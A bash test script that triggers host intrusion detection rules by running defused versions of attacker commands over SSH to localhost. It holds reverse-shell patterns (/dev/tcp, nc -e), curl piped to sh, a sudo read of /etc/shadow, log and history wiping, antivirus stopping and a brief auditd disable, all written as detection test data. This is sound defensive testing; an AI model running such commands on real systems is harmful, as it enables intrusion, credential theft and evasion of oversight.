#!/bin/bash
# Live test of the command monitoring rules (0860-command_rules.xml). Run ON a test agent, as a
# user who can sudo:   ./test-command-rules.sh <that user's password>
# Harmless versions of attacker commands, each through an SSH login to 127.0.0.1 (so auditd
# records the person, auid). Needs sshpass and SSH password login on the test machine. The expected
# rule is in the comment; check the alerts (rule.id 100751-100780) in the dashboard.
PW=$1
O="-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o PubkeyAuthentication=no -o PreferredAuthentications=password -o LogLevel=ERROR"
S()  { sshpass -p "$PW" ssh $O "$(id -un)"@127.0.0.1 "$1" 2>/dev/null; sleep 1; }
ST() { sshpass -p "$PW" ssh -tt $O "$(id -un)"@127.0.0.1 "$1" >/dev/null 2>&1; sleep 1; }
SU="echo '$PW' | sudo -S -p ''"

ST 'uname -n'                                                         # 100751 terminal command
S  "bash -c 'exec 3<>/dev/tcp/127.0.0.1/9' || true"                   # 100752 /dev/tcp
S  'nc -e /bin/true 127.0.0.1 9 || true'                              # 100753 nc -e
S  "python3 -c 'import socket; socket.socket()'"                      # 100754 python socket
S  "sh -c 'curl -s http://127.0.0.1:9/x | sh' || true"                # 100755 curl | sh
S  'cp /bin/true /tmp/rb-bin && chmod +x /tmp/rb-bin && /tmp/rb-bin; rm -f /tmp/rb-bin'   # 100758 + 100756
S  "printf '#!/bin/sh\ntrue\n' > /tmp/rb-s.sh; chmod 755 /tmp/rb-s.sh; /tmp/rb-s.sh"     # 100757
S  'sh /tmp/rb-s.sh; rm -f /tmp/rb-s.sh'                              # 100759
S  "$SU cat /etc/shadow > /dev/null"                                  # 100771
S  "$SU sh -c 'echo x > /var/log/rb-test.log; truncate -s 0 /var/log/rb-test.log; rm -f /var/log/rb-test.log'"  # 100760
S  'ln -sf /dev/null /tmp/rb-test_history; rm -f /tmp/rb-test_history'   # 100761
S  "$SU systemctl stop clamav-freshclam; $SU systemctl start clamav-freshclam"   # 100763
S  "$SU -u www-data /usr/bin/id > /dev/null"                          # 100765
S  "sh -c 'echo stratum+tcp://pool.invalid:3333 > /dev/null'"         # 100766
S  "$SU modprobe dummy; $SU modprobe -r dummy"                        # 100775
S  "$SU touch /etc/audit/rb-test; $SU rm -f /etc/audit/rb-test"       # 100780
S  "$SU auditctl -e 0 > /dev/null; $SU auditctl -e 1 > /dev/null"     # 100762 (last: re-enables right away)
echo done
